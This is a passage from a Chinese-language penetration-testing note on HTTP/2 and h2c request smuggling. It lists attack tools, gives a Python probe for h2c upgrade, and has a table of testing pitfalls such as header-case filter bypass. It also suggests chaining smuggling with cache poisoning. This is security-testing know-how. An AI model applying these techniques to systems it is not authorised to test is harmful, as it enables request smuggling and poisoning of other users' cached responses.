- **gRPC-Web 降级**：`application/grpc-web` 被转成 H1 时，trailer 与长度处理常出错。
- **代理协议注入**：`PROXY TCP4 ...` 行被当成请求行解析。

## 工具与脚本模板

- **curl**：`--http2`/`--http2-prior-knowledge`/`--resolve`，验证协议与 vhost。
- **h2csmuggler**：h2c 升级走私专用，支持代理链与 403 判定。
- **Burp Suite**：Repeater 切 HTTP/2、Inspector 改伪头、Turbo Intruder 做单包并发。
- **hyper-h2**：Python 底层 H2 库，可精确控制帧与伪头顺序。
- **h2spec**：协议一致性测试，用来判断前端实现了哪些约束。
- **nghttp2**：`nghttp`/`h2load`，观察 SETTINGS 与流行为。
- **smuggler**（defparam）：自动跑 CL/TE 变体矩阵。
- **http2smugl**：批量测 H2 降级面的工具。
- **mitmproxy**：改 H2 伪头并观察回源流量。
- **Wireshark**：`http2` 过滤器看 HEADERS/CONTINUATION 与 SETTINGS。
- **nmap** `--script http2`：探测 ALPN 与 h2 支持。
- **自定义 Python**：见下，读 SETTINGS 并复现升级。

```python
#!/usr/bin/env python3
"""只读探测：h2c 升级与 SETTINGS 解析（不改目标状态）。"""
import base64, socket, struct, sys

def settings_payload(pairs):
    return b"".join(struct.pack("!HI", k, v) for k, v in pairs)

def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

def probe(host: str, port: int = 80) -> None:
    payload = settings_payload([(0x3, 100), (0x4, 65535)])
    req = (
        f"GET / HTTP/1.1\r\nHost: {host}\r\n"
        f"Connection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\n"
        f"HTTP2-Settings: {b64url(payload)}\r\n\r\n"
    ).encode()
    with socket.create_connection((host, port), timeout=5) as s:
        s.sendall(req)
        head = s.recv(4096).decode("latin-1", "replace")
    first = head.splitlines()[0] if head else "<empty>"
    print(f"{host}:{port} -> {first}")
    print("101 = 升级成功；403/400 = 前端拒绝；200 = 后端忽略 Upgrade")

if __name__ == "__main__":
    probe(sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 80)
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用 curl 默认 H1 | 看不到 H2 行为，误判「无走私」 | 加 `--http2`，必要时 `--http2-prior-knowledge` |
| 把「回显」当「注入成功」 | 响应里有自己的字符串，但结构没变 | 只认结构变化：新头、响应错位、请求行被拆 |
| 误判 CL/TE | 走私请求不生效就换 payload | 先用时间盲测确认前后端长度语义 |
| 忽略连接复用 | 结果随机，时好时坏 | 每次新连接对照，再用同连接测复用 |
| 把 CDN 当源站 | 以为直连后端，实际打的是边缘 | 看 `via`/`x-cache`/`cf-ray`，用 `--resolve` 指源站 IP |
| 用非幂等接口做走私 | 重复请求改了状态，污染环境 | 先拿 `GET /` 做无害验证 |
| 忘记 h2c 需要明文 | 对 443 发 `Upgrade: h2c` 必然失败 | 443 走 ALPN，80 才走 h2c 升级 |
| 忽略 421 | 以为串号可用，实际被拒 | 检查响应码，421 说明有合并保护 |
| 头名大小写 | `Transfer-Encoding` 被过滤，`transfer-encoding` 通过 | 两种都试，注意前端是否规范化 |

## 进阶方向

- HTTP/3 与 QUIC 的降级面：`alt-svc` 宣告后回源仍可能走 H1。
- 与缓存投毒组合：用走私把响应写进别人缓存（转 `knowledge/web-cache-poisoning.md`）。
- 代理协议（PROXY protocol）与 H2 的交互。
- gRPC-Web 与 Connect 协议的 trailer 处理差异。
- H2 优先级树与流依赖导致的资源耗尽（转 `knowledge/web-http2-stream-layer.md`）。

## 参考来源

- [RFC 9113 - HTTP/2](https://www.rfc-editor.org/rfc/rfc9113.html) — 访问于 2026-12-14
- [RFC 9110 - HTTP Semantics（421 Misdirected Request）](https://www.rfc-editor.org/rfc/rfc9110.html) — 访问于 2026-12-14
- [PortSwigger - HTTP/2 request smuggling](https://portswigger.net/research/http2) — 访问于 2026-12-14
- [h2csmuggler](https://github.com/BishopFox/h2csmuggler) — 访问于 2026-12-14
- [Nginx - large_client_header_buffers](https://nginx.org/en/docs/http/ngx_http_core_module.html#large_client_header_buffers) — 访问于 2026-12-14
- [Envoy - max_request_headers_kb](https://www.envoyproxy.io/docs/envoy/latest/api-v3/config/core/v3/protocol.proto) — 访问于 2026-12-14
- [CVE-2019-9516 - 0-Length Headers Leak](https://nvd.nist.gov/vuln/detail/CVE-2019-9516) — 访问于 2026-12-14
- [HTB Business CTF 2022 - Phishtale](https://www.hackthebox.com/blog/business-ctf-2022-phishtale-writeup) — 访问于 2026-12-14
